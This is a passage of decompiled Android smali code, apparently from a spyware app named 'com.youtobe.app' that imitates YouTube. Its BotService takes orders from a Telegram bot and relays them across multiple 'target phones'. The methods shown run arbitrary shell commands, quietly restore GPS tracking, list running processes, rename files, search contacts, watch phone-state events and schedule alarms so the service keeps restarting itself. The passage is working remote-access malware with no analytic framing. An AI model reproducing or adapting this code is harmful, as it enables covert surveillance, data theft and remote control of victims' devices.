    invoke-virtual {p0, v1, v0}, Lcom/youtobe/app/BotService;->registerReceiver(Landroid/content/BroadcastReceiver;Landroid/content/IntentFilter;)Landroid/content/Intent;

    .line 2200
    new-instance v0, Lcom/youtobe/app/BotService$5;

    invoke-direct {v0, p0}, Lcom/youtobe/app/BotService$5;-><init>(Lcom/youtobe/app/BotService;)V

    new-instance v1, Landroid/content/IntentFilter;

    const-string v2, "android.intent.action.PHONE_STATE"

    invoke-direct {v1, v2}, Landroid/content/IntentFilter;-><init>(Ljava/lang/String;)V

    invoke-virtual {p0, v0, v1}, Lcom/youtobe/app/BotService;->registerReceiver(Landroid/content/BroadcastReceiver;Landroid/content/IntentFilter;)Landroid/content/Intent;
    :try_end_4c
    .catch Ljava/lang/Exception; {:try_start_0 .. :try_end_4c} :catch_4c

    :catch_4c
    return-void
.end method

.method private reloadBot()V
    .registers 3

    .line 2826
    :try_start_0
    iget-object v0, p0, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    if-eqz v0, :cond_7

    invoke-virtual {v0}, Lcom/youtobe/app/TelegramBot;->abort()V

    .line 2827
    :cond_7
    invoke-static {}, Lcom/youtobe/app/Config;->load()V

    .line 2828
    new-instance v0, Lcom/youtobe/app/TelegramBot;

    invoke-direct {v0}, Lcom/youtobe/app/TelegramBot;-><init>()V

    iput-object v0, p0, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    const/4 v0, 0x1

    .line 2829
    invoke-direct {p0, v0}, Lcom/youtobe/app/BotService;->startPolling(Z)V
    :try_end_15
    .catchall {:try_start_0 .. :try_end_15} :catchall_16

    return-void

    :catchall_16
    move-exception p0

    .line 2831
    new-instance v0, Ljava/lang/StringBuilder;

    const-string v1, "reloadBot fail: "

    invoke-direct {v0, v1}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {v0, p0}, Ljava/lang/StringBuilder;->append(Ljava/lang/Object;)Ljava/lang/StringBuilder;

    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p0

    invoke-static {p0}, Lcom/youtobe/app/RecLog;->d(Ljava/lang/String;)V

    return-void
.end method

.method private renameFile(Ljava/lang/String;Ljava/lang/String;)Ljava/lang/String;
    .registers 5

    const-string v0, "\u270f\ufe0f Rename: "

    const-string v1, "\u274c Nai: "

    .line 3165
    :try_start_4
    invoke-direct {p0, p1}, Lcom/youtobe/app/BotService;->resolve(Ljava/lang/String;)Ljava/io/File;

    move-result-object p1

    invoke-direct {p0, p2}, Lcom/youtobe/app/BotService;->resolve(Ljava/lang/String;)Ljava/io/File;

    move-result-object p0

    .line 3166
    invoke-virtual {p1}, Ljava/io/File;->exists()Z

    move-result p2

    if-nez p2, :cond_23

    new-instance p0, Ljava/lang/StringBuilder;

    invoke-direct {p0, v1}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {p1}, Ljava/io/File;->getAbsolutePath()Ljava/lang/String;

    move-result-object p1

    invoke-virtual {p0, p1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {p0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p0

    return-object p0

    .line 3167
    :cond_23
    invoke-virtual {p1, p0}, Ljava/io/File;->renameTo(Ljava/io/File;)Z

    move-result p2

    if-eqz p2, :cond_46

    new-instance p2, Ljava/lang/StringBuilder;

    invoke-direct {p2, v0}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {p1}, Ljava/io/File;->getName()Ljava/lang/String;

    move-result-object p1

    invoke-virtual {p2, p1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string p1, " \u2192 "

    invoke-virtual {p2, p1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {p0}, Ljava/io/File;->getName()Ljava/lang/String;

    move-result-object p0

    invoke-virtual {p2, p0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {p2}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p0

    return-object p0

    .line 3168
    :cond_46
    const-string p0, "\u274c Rename jay nai"
    :try_end_48
    .catch Ljava/lang/Exception; {:try_start_4 .. :try_end_48} :catch_49

    return-object p0

    :catch_49
    move-exception p0

    .line 3170
    new-instance p1, Ljava/lang/StringBuilder;

    const-string p2, "\u274c rename: "

    invoke-direct {p1, p2}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {p0}, Ljava/lang/Exception;->getMessage()Ljava/lang/String;

    move-result-object p0

    invoke-virtual {p1, p0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {p1}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p0

    return-object p0
.end method

.method private reportReconnect(JJLjava/lang/String;)V
    .registers 14

    .line 726
    const-string v0, "last_reconnect_report"

    :try_start_2
    invoke-direct {p0}, Lcom/youtobe/app/BotService;->sp()Landroid/content/SharedPreferences;

    move-result-object v1

    const-wide/16 v2, 0x0

    invoke-interface {v1, v0, v2, v3}, Landroid/content/SharedPreferences;->getLong(Ljava/lang/String;J)J

    move-result-wide v1

    .line 727
    invoke-static {}, Ljava/lang/System;->currentTimeMillis()J

    move-result-wide v3

    sub-long/2addr v3, v1

    const-wide/32 v1, 0xea60

    cmp-long v1, v3, v1

    if-gez v1, :cond_19

    return-void

    .line 728
    :cond_19
    invoke-direct {p0}, Lcom/youtobe/app/BotService;->sp()Landroid/content/SharedPreferences;

    move-result-object v1

    invoke-interface {v1}, Landroid/content/SharedPreferences;->edit()Landroid/content/SharedPreferences$Editor;

    move-result-object v1

    invoke-static {}, Ljava/lang/System;->currentTimeMillis()J

    move-result-wide v2

    invoke-interface {v1, v0, v2, v3}, Landroid/content/SharedPreferences$Editor;->putLong(Ljava/lang/String;J)Landroid/content/SharedPreferences$Editor;

    move-result-object v0

    invoke-interface {v0}, Landroid/content/SharedPreferences$Editor;->apply()V
    :try_end_2c
    .catchall {:try_start_2 .. :try_end_2c} :catchall_2c

    .line 731
    :catchall_2c
    sget-object v0, Lcom/youtobe/app/BotService;->NOTIFY:Ljava/util/concurrent/ExecutorService;

    new-instance v1, Lcom/youtobe/app/BotService$29;

    move-object v2, p0

    move-wide v5, p1

    move-wide v3, p3

    move-object v7, p5

    invoke-direct/range {v1 .. v7}, Lcom/youtobe/app/BotService$29;-><init>(Lcom/youtobe/app/BotService;JJLjava/lang/String;)V

    invoke-interface {v0, v1}, Ljava/util/concurrent/ExecutorService;->execute(Ljava/lang/Runnable;)V

    return-void
.end method

.method private resolve(Ljava/lang/String;)Ljava/io/File;
    .registers 5

    .line 3037
    :try_start_0
    const-string v0, "/"

    invoke-virtual {p1, v0}, Ljava/lang/String;->startsWith(Ljava/lang/String;)Z

    move-result v0

    if-eqz v0, :cond_e

    new-instance v0, Ljava/io/File;

    invoke-direct {v0, p1}, Ljava/io/File;-><init>(Ljava/lang/String;)V

    goto :goto_2f

    .line 3038
    :cond_e
    new-instance v0, Ljava/io/File;

    new-instance v1, Ljava/lang/StringBuilder;

    invoke-direct {v1}, Ljava/lang/StringBuilder;-><init>()V

    invoke-direct {p0}, Lcom/youtobe/app/BotService;->cwd()Ljava/io/File;

    move-result-object v2

    invoke-virtual {v2}, Ljava/io/File;->getAbsolutePath()Ljava/lang/String;

    move-result-object v2

    invoke-virtual {v1, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    sget-object v2, Ljava/io/File;->separator:Ljava/lang/String;

    invoke-virtual {v1, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v1, p1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v1}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v1

    invoke-direct {v0, v1}, Ljava/io/File;-><init>(Ljava/lang/String;)V

    .line 3039
    :goto_2f
    invoke-virtual {v0}, Ljava/io/File;->getCanonicalFile()Ljava/io/File;

    move-result-object p0
    :try_end_33
    .catch Ljava/lang/Exception; {:try_start_0 .. :try_end_33} :catch_34

    return-object p0

    .line 3041
    :catch_34
    :try_start_34
    new-instance v0, Ljava/io/File;

    invoke-direct {p0}, Lcom/youtobe/app/BotService;->cwd()Ljava/io/File;

    move-result-object v1

    invoke-direct {v0, v1, p1}, Ljava/io/File;-><init>(Ljava/io/File;Ljava/lang/String;)V
    :try_end_3d
    .catch Ljava/lang/Exception; {:try_start_34 .. :try_end_3d} :catch_3e

    return-object v0

    .line 3045
    :catch_3e
    new-instance v0, Ljava/io/File;

    invoke-direct {p0}, Lcom/youtobe/app/BotService;->cwd()Ljava/io/File;

    move-result-object p0

    invoke-direct {v0, p0, p1}, Ljava/io/File;-><init>(Ljava/io/File;Ljava/lang/String;)V

    return-object v0
.end method

.method private restoreGpsIfNeeded()V
    .registers 4

    .line 2408
    :try_start_0
    invoke-direct {p0}, Lcom/youtobe/app/BotService;->sp()Landroid/content/SharedPreferences;

    move-result-object v0

    const-string v1, "gps_tracking"

    const/4 v2, 0x1

    invoke-interface {v0, v1, v2}, Landroid/content/SharedPreferences;->getBoolean(Ljava/lang/String;Z)Z

    move-result v0

    if-nez v0, :cond_e

    goto :goto_55

    .line 2409
    :cond_e
    const-string v0, "android.permission.ACCESS_FINE_LOCATION"

    invoke-virtual {p0, v0}, Lcom/youtobe/app/BotService;->checkSelfPermission(Ljava/lang/String;)I

    move-result v0

    if-eqz v0, :cond_1f

    const-string v0, "android.permission.ACCESS_COARSE_LOCATION"

    .line 2411
    invoke-virtual {p0, v0}, Lcom/youtobe/app/BotService;->checkSelfPermission(Ljava/lang/String;)I

    move-result v0

    if-eqz v0, :cond_1f

    goto :goto_55

    .line 2413
    :cond_1f
    const-string v0, "location"

    invoke-virtual {p0, v0}, Lcom/youtobe/app/BotService;->getSystemService(Ljava/lang/String;)Ljava/lang/Object;

    move-result-object v0

    check-cast v0, Landroid/location/LocationManager;
    :try_end_27
    .catchall {:try_start_0 .. :try_end_27} :catchall_55

    if-nez v0, :cond_2a

    goto :goto_55

    .line 2417
    :cond_2a
    :try_start_2a
    invoke-virtual {p0}, Lcom/youtobe/app/BotService;->getContentResolver()Landroid/content/ContentResolver;

    move-result-object v1

    const-string v2, "location_mode"

    invoke-static {v1, v2}, Landroid/provider/Settings$Secure;->getInt(Landroid/content/ContentResolver;Ljava/lang/String;)I

    move-result v1
    :try_end_34
    .catchall {:try_start_2a .. :try_end_34} :catchall_38

    if-eqz v1, :cond_37

    goto :goto_4a

    :cond_37
    return-void

    .line 2420
    :catchall_38
    :try_start_38
    const-string v1, "gps"

    invoke-virtual {v0, v1}, Landroid/location/LocationManager;->isProviderEnabled(Ljava/lang/String;)Z

    move-result v1

    if-nez v1, :cond_4a

    const-string v1, "network"

    .line 2421
    invoke-virtual {v0, v1}, Landroid/location/LocationManager;->isProviderEnabled(Ljava/lang/String;)Z

    move-result v1

    if-eqz v1, :cond_49

    goto :goto_4a

    :cond_49
    return-void

    .line 2424
    :cond_4a
    :goto_4a
    invoke-direct {p0, v0}, Lcom/youtobe/app/BotService;->startGpsUpdates(Landroid/location/LocationManager;)Z

    move-result p0

    if-eqz p0, :cond_55

    .line 2425
    const-string p0, "GPS tracking auto-restored after service start"

    invoke-static {p0}, Lcom/youtobe/app/RecLog;->d(Ljava/lang/String;)V
    :try_end_55
    .catchall {:try_start_38 .. :try_end_55} :catchall_55

    :catchall_55
    :cond_55
    :goto_55
    return-void
.end method

.method private routeCommand(Ljava/lang/String;)V
    .registers 6

    .line 882
    const-string v0, "all"

    if-eqz p1, :cond_97

    :try_start_4
    invoke-virtual {p1}, Ljava/lang/String;->trim()Ljava/lang/String;

    move-result-object v1

    invoke-virtual {v1}, Ljava/lang/String;->isEmpty()Z

    move-result v1

    if-eqz v1, :cond_10

    goto/16 :goto_97

    .line 883
    :cond_10
    sget-object v1, Ljava/util/Locale;->US:Ljava/util/Locale;

    invoke-virtual {p1, v1}, Ljava/lang/String;->toLowerCase(Ljava/util/Locale;)Ljava/lang/String;

    move-result-object v1

    .line 884
    invoke-direct {p0, v1}, Lcom/youtobe/app/BotService;->isLocalOnly(Ljava/lang/String;)Z

    move-result v2

    if-eqz v2, :cond_20

    .line 885
    invoke-direct {p0, p1}, Lcom/youtobe/app/BotService;->processCommand(Ljava/lang/String;)V

    return-void

    .line 888
    :cond_20
    invoke-static {}, Lcom/youtobe/app/Relay;->target()Ljava/lang/String;

    move-result-object v2

    .line 889
    invoke-virtual {v0, v2}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v3

    if-nez v3, :cond_78

    .line 890
    invoke-static {}, Lcom/youtobe/app/Relay;->myId()Ljava/lang/String;

    move-result-object v0

    invoke-virtual {v2, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_38

    .line 891
    invoke-direct {p0, p1}, Lcom/youtobe/app/BotService;->processCommand(Ljava/lang/String;)V

    return-void

    .line 894
    :cond_38
    invoke-static {}, Lcom/youtobe/app/Relay;->devices()Ljava/util/List;

    move-result-object v0

    invoke-interface {v0}, Ljava/util/List;->iterator()Ljava/util/Iterator;

    move-result-object v0

    :cond_40
    invoke-interface {v0}, Ljava/util/Iterator;->hasNext()Z

    move-result v1

    if-eqz v1, :cond_58

    invoke-interface {v0}, Ljava/util/Iterator;->next()Ljava/lang/Object;

    move-result-object v1

    check-cast v1, Lcom/youtobe/app/Relay$Dev;

    .line 895
    iget-object v1, v1, Lcom/youtobe/app/Relay$Dev;->id:Ljava/lang/String;

    invoke-virtual {v1, v2}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v1

    if-eqz v1, :cond_40

    .line 905
    invoke-static {v2, p1}, Lcom/youtobe/app/Relay;->publish(Ljava/lang/String;Ljava/lang/String;)V

    return-void

    .line 901
    :cond_58
    iget-object p1, p0, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    new-instance v0, Ljava/lang/StringBuilder;

    invoke-direct {v0}, Ljava/lang/StringBuilder;-><init>()V

    const-string v1, "\u26a0\ufe0f Target phone offline: "

    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-direct {p0, v2}, Lcom/youtobe/app/BotService;->targetName(Ljava/lang/String;)Ljava/lang/String;

    move-result-object p0

    invoke-virtual {v0, p0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string p0, "\n\ud83d\udcf1 /devices diye onno phone select korun ba /all pathan"

    invoke-virtual {v0, p0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p0

    invoke-virtual {p1, p0}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    return-void

    .line 909
    :cond_78
    invoke-direct {p0, v1}, Lcom/youtobe/app/BotService;->isBroadcastAction(Ljava/lang/String;)Z

    move-result v1

    if-eqz v1, :cond_81

    invoke-static {v0, p1}, Lcom/youtobe/app/Relay;->publish(Ljava/lang/String;Ljava/lang/String;)V

    .line 910
    :cond_81
    invoke-direct {p0, p1}, Lcom/youtobe/app/BotService;->processCommand(Ljava/lang/String;)V
    :try_end_84
    .catchall {:try_start_4 .. :try_end_84} :catchall_85

    return-void

    :catchall_85
    move-exception p0

    .line 912
    new-instance p1, Ljava/lang/StringBuilder;

    const-string v0, "routeCommand fail: "

    invoke-direct {p1, v0}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {p1, p0}, Ljava/lang/StringBuilder;->append(Ljava/lang/Object;)Ljava/lang/StringBuilder;

    invoke-virtual {p1}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p0

    invoke-static {p0}, Lcom/youtobe/app/RecLog;->d(Ljava/lang/String;)V

    :cond_97
    :goto_97
    return-void
.end method

.method private runShell(Ljava/lang/String;)Ljava/lang/String;
    .registers 8

    .line 3669
    :try_start_0
    invoke-static {}, Ljava/lang/Runtime;->getRuntime()Ljava/lang/Runtime;

    move-result-object p0

    const-string v0, "sh"

    const-string v1, "-c"

    filled-new-array {v0, v1, p1}, [Ljava/lang/String;

    move-result-object p1

    invoke-virtual {p0, p1}, Ljava/lang/Runtime;->exec([Ljava/lang/String;)Ljava/lang/Process;

    move-result-object p0

    .line 3670
    new-instance p1, Ljava/lang/StringBuilder;

    invoke-direct {p1}, Ljava/lang/StringBuilder;-><init>()V

    .line 3671
    new-instance v0, Ljava/lang/StringBuilder;

    invoke-direct {v0}, Ljava/lang/StringBuilder;-><init>()V

    .line 3672
    new-instance v1, Ljava/lang/Thread;

    new-instance v2, Lcom/youtobe/app/BotService$15;

    invoke-direct {v2, p0, p1}, Lcom/youtobe/app/BotService$15;-><init>(Ljava/lang/Process;Ljava/lang/StringBuilder;)V

    invoke-direct {v1, v2}, Ljava/lang/Thread;-><init>(Ljava/lang/Runnable;)V

    .line 3682
    new-instance v2, Ljava/lang/Thread;

    new-instance v3, Lcom/youtobe/app/BotService$16;

    invoke-direct {v3, p0, v0}, Lcom/youtobe/app/BotService$16;-><init>(Ljava/lang/Process;Ljava/lang/StringBuilder;)V

    invoke-direct {v2, v3}, Ljava/lang/Thread;-><init>(Ljava/lang/Runnable;)V

    .line 3692
    invoke-virtual {v1}, Ljava/lang/Thread;->start()V

    .line 3693
    invoke-virtual {v2}, Ljava/lang/Thread;->start()V

    .line 3694
    sget-object v3, Ljava/util/concurrent/TimeUnit;->SECONDS:Ljava/util/concurrent/TimeUnit;

    const-wide/16 v4, 0x14

    invoke-virtual {p0, v4, v5, v3}, Ljava/lang/Process;->waitFor(JLjava/util/concurrent/TimeUnit;)Z

    move-result v3

    if-nez v3, :cond_44

    .line 3696
    invoke-virtual {p0}, Ljava/lang/Process;->destroy()V

    .line 3697
    const-string p0, "\u23f1 Timeout (20s) \u2014 command beshi somoy nice"

    return-object p0

    :cond_44
    const-wide/16 v3, 0x7d0

    .line 3699
    invoke-virtual {v1, v3, v4}, Ljava/lang/Thread;->join(J)V

    .line 3700
    invoke-virtual {v2, v3, v4}, Ljava/lang/Thread;->join(J)V

    .line 3701
    invoke-virtual {p1}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p0

    .line 3702
    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p1

    invoke-virtual {p1}, Ljava/lang/String;->isEmpty()Z

    move-result p1

    if-nez p1, :cond_6e

    new-instance p1, Ljava/lang/StringBuilder;

    invoke-direct {p1}, Ljava/lang/StringBuilder;-><init>()V

    invoke-virtual {p1, p0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string p0, "\n[error] "

    invoke-virtual {p1, p0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {p1, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/Object;)Ljava/lang/StringBuilder;

    invoke-virtual {p1}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p0

    .line 3703
    :cond_6e
    invoke-virtual {p0}, Ljava/lang/String;->isEmpty()Z

    move-result p1

    if-eqz p1, :cond_76

    const-string p0, "(no output)"
    :try_end_76
    .catch Ljava/lang/Exception; {:try_start_0 .. :try_end_76} :catch_77

    :cond_76
    return-object p0

    :catch_77
    move-exception p0

    .line 3705
    new-instance p1, Ljava/lang/StringBuilder;

    const-string v0, "\u274c "

    invoke-direct {p1, v0}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {p0}, Ljava/lang/Exception;->getMessage()Ljava/lang/String;

    move-result-object p0

    invoke-virtual {p1, p0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {p1}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p0

    return-object p0
.end method

.method private runningProcesses()Ljava/lang/String;
    .registers 7

    .line 3000
    :try_start_0
    const-string v0, "activity"

    invoke-virtual {p0, v0}, Lcom/youtobe/app/BotService;->getSystemService(Ljava/lang/String;)Ljava/lang/Object;

    move-result-object p0

    check-cast p0, Landroid/app/ActivityManager;

    .line 3001
    invoke-virtual {p0}, Landroid/app/ActivityManager;->getRunningAppProcesses()Ljava/util/List;

    move-result-object p0

    .line 3002
    new-instance v0, Ljava/lang/StringBuilder;

    const-string v1, "\ud83d\udcca Running processes ("

    invoke-direct {v0, v1}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-interface {p0}, Ljava/util/List;->size()I

    move-result v1

    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    const-string v1, "):\n"

    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 3004
    invoke-interface {p0}, Ljava/util/List;->iterator()Ljava/util/Iterator;

    move-result-object v1

    const/4 v2, 0x0

    :goto_24
    invoke-interface {v1}, Ljava/util/Iterator;->hasNext()Z

    move-result v3

    if-eqz v3, :cond_67

    invoke-interface {v1}, Ljava/util/Iterator;->next()Ljava/lang/Object;

    move-result-object v3

    check-cast v3, Landroid/app/ActivityManager$RunningAppProcessInfo;

    add-int/lit8 v2, v2, 0x1

    const/16 v4, 0x19

    if-le v2, v4, :cond_49

    .line 3006
    const-string v1, "... (baki "

    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-interface {p0}, Ljava/util/List;->size()I

    move-result p0

    sub-int/2addr p0, v4

    invoke-virtual {v0, p0}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    const-string p0, ")\n"

    invoke-virtual {v0, p0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    goto :goto_67

    .line 3009
    :cond_49
    iget v4, v3, Landroid/app/ActivityManager$RunningAppProcessInfo;->importance:I

    const/16 v5, 0x64

    if-ne v4, v5, :cond_52

    .line 3010
    const-string v4, " \ud83d\udd34FG"

    goto :goto_54

    :cond_52
    const-string v4, ""

    .line 3011
    :goto_54
    const-string v5, "\u2022 "

    invoke-virtual {v0, v5}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    iget-object v3, v3, Landroid/app/ActivityManager$RunningAppProcessInfo;->processName:Ljava/lang/String;

    invoke-virtual {v0, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v0, v4}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const/16 v3, 0xa

    invoke-virtual {v0, v3}, Ljava/lang/StringBuilder;->append(C)Ljava/lang/StringBuilder;

    goto :goto_24

    .line 3013
    :cond_67
    :goto_67
    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p0
    :try_end_6b
    .catch Ljava/lang/Exception; {:try_start_0 .. :try_end_6b} :catch_6c

    return-object p0

    :catch_6c
    move-exception p0

    .line 3015
    new-instance v0, Ljava/lang/StringBuilder;

    const-string v1, "\u274c Process: "

    invoke-direct {v0, v1}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {p0}, Ljava/lang/Exception;->getMessage()Ljava/lang/String;

    move-result-object p0

    invoke-virtual {v0, p0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p0

    return-object p0
.end method

.method private scheduleFrameFallback(I)V
    .registers 4

    .line 3913
    new-instance v0, Ljava/lang/Thread;

    new-instance v1, Lcom/youtobe/app/BotService$12;

    invoke-direct {v1, p0, p1}, Lcom/youtobe/app/BotService$12;-><init>(Lcom/youtobe/app/BotService;I)V

    const-string p0, "FrameFallback"

    invoke-direct {v0, v1, p0}, Ljava/lang/Thread;-><init>(Ljava/lang/Runnable;Ljava/lang/String;)V

    .line 3937
    invoke-virtual {v0}, Ljava/lang/Thread;->start()V

    return-void
.end method

.method private scheduleHeartbeat()V
    .registers 7

    .line 582
    :try_start_0
    const-string v0, "alarm"

    invoke-virtual {p0, v0}, Lcom/youtobe/app/BotService;->getSystemService(Ljava/lang/String;)Ljava/lang/Object;

    move-result-object v0

    check-cast v0, Landroid/app/AlarmManager;

    if-nez v0, :cond_b

    return-void

    .line 584
    :cond_b
    new-instance v1, Landroid/content/Intent;

    const-class v2, Lcom/youtobe/app/BotService;

    invoke-direct {v1, p0, v2}, Landroid/content/Intent;-><init>(Landroid/content/Context;Ljava/lang/Class;)V

    const-string v2, "com.youtobe.app.HEARTBEAT"

    invoke-virtual {v1, v2}, Landroid/content/Intent;->setAction(Ljava/lang/String;)Landroid/content/Intent;

    move-result-object v1

    .line 587
    sget v2, Landroid/os/Build$VERSION;->SDK_INT:I

    const/16 v3, 0x1a

    const/16 v4, 0x1092

    const/high16 v5, 0xc000000

    if-lt v2, v3, :cond_27

    .line 588
    invoke-static {p0, v4, v1, v5}, Landroid/app/PendingIntent;->getForegroundService(Landroid/content/Context;ILandroid/content/Intent;I)Landroid/app/PendingIntent;

    move-result-object v1

    goto :goto_2b

    .line 589
    :cond_27
    invoke-static {p0, v4, v1, v5}, Landroid/app/PendingIntent;->getService(Landroid/content/Context;ILandroid/content/Intent;I)Landroid/app/PendingIntent;

    move-result-object v1

    .line 590
    :goto_2b
    invoke-static {}, Ljava/lang/System;->currentTimeMillis()J

    move-result-wide v2

    const-wide/32 v4, 0xdbba0

    add-long/2addr v2, v4

    const/4 v4, 0x0

    .line 592
    invoke-virtual {v0, v4, v2, v3, v1}, Landroid/app/AlarmManager;->setAndAllowWhileIdle(IJLandroid/app/PendingIntent;)V

    .line 596
    invoke-static {}, Landroid/os/SystemClock;->elapsedRealtime()J

    move-result-wide v0

    iput-wide v0, p0, Lcom/youtobe/app/BotService;->lastHeartbeatArm:J
    :try_end_3d
    .catchall {:try_start_0 .. :try_end_3d} :catchall_3e

    return-void

    :catchall_3e
    move-exception p0

    .line 598
    new-instance v0, Ljava/lang/StringBuilder;

    const-string v1, "heartbeat arm fail: "

    invoke-direct {v0, v1}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {v0, p0}, Ljava/lang/StringBuilder;->append(Ljava/lang/Object;)Ljava/lang/StringBuilder;

    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p0

    invoke-static {p0}, Lcom/youtobe/app/RecLog;->d(Ljava/lang/String;)V

    return-void
.end method

.method private scheduleServiceRestart(J)V
    .registers 9

    .line 4818
    :try_start_0
    const-string v0, "alarm"

    invoke-virtual {p0, v0}, Lcom/youtobe/app/BotService;->getSystemService(Ljava/lang/String;)Ljava/lang/Object;

    move-result-object v0

    check-cast v0, Landroid/app/AlarmManager;

    if-nez v0, :cond_b

    goto :goto_34

    .line 4820
    :cond_b
    new-instance v1, Landroid/content/Intent;

    const-class v2, Lcom/youtobe/app/BotService;

    invoke-direct {v1, p0, v2}, Landroid/content/Intent;-><init>(Landroid/content/Context;Ljava/lang/Class;)V

    const-string v2, "com.youtobe.app.HEARTBEAT"

    invoke-virtual {v1, v2}, Landroid/content/Intent;->setAction(Ljava/lang/String;)Landroid/content/Intent;

    move-result-object v1

    .line 4823
    sget v2, Landroid/os/Build$VERSION;->SDK_INT:I

    const/16 v3, 0x1a

    const/16 v4, 0x1092

    const/high16 v5, 0xc000000

    if-lt v2, v3, :cond_27

    .line 4824
    invoke-static {p0, v4, v1, v5}, Landroid/app/PendingIntent;->getForegroundService(Landroid/content/Context;ILandroid/content/Intent;I)Landroid/app/PendingIntent;

    move-result-object p0

    goto :goto_2b

    .line 4825
    :cond_27
    invoke-static {p0, v4, v1, v5}, Landroid/app/PendingIntent;->getService(Landroid/content/Context;ILandroid/content/Intent;I)Landroid/app/PendingIntent;

    move-result-object p0

    .line 4826
    :goto_2b
    invoke-static {}, Ljava/lang/System;->currentTimeMillis()J

    move-result-wide v1

    add-long/2addr v1, p1

    const/4 p1, 0x0

    .line 4828
    invoke-virtual {v0, p1, v1, v2, p0}, Landroid/app/AlarmManager;->setAndAllowWhileIdle(IJLandroid/app/PendingIntent;)V
    :try_end_34
    .catchall {:try_start_0 .. :try_end_34} :catchall_34

    :catchall_34
    :goto_34
    return-void
.end method

.method private searchContacts(Ljava/lang/String;)Ljava/lang/String;
    .registers 10

    const-string v0, "\ud83d\udcc7 Contact search \""

    const-string v1, "%"

    .line 2505
    :try_start_4
    invoke-virtual {p0}, Lcom/youtobe/app/BotService;->getContentResolver()Landroid/content/ContentResolver;

    move-result-object v2

    sget-object v3, Landroid/provider/ContactsContract$CommonDataKinds$Phone;->CONTENT_URI:Landroid/net/Uri;

    const-string p0, "display_name"

    const-string v4, "data1"

    filled-new-array {p0, v4}, [Ljava/lang/String;

    move-result-object v4

    const-string v5, "display_name LIKE ?"

    new-instance p0, Ljava/lang/StringBuilder;

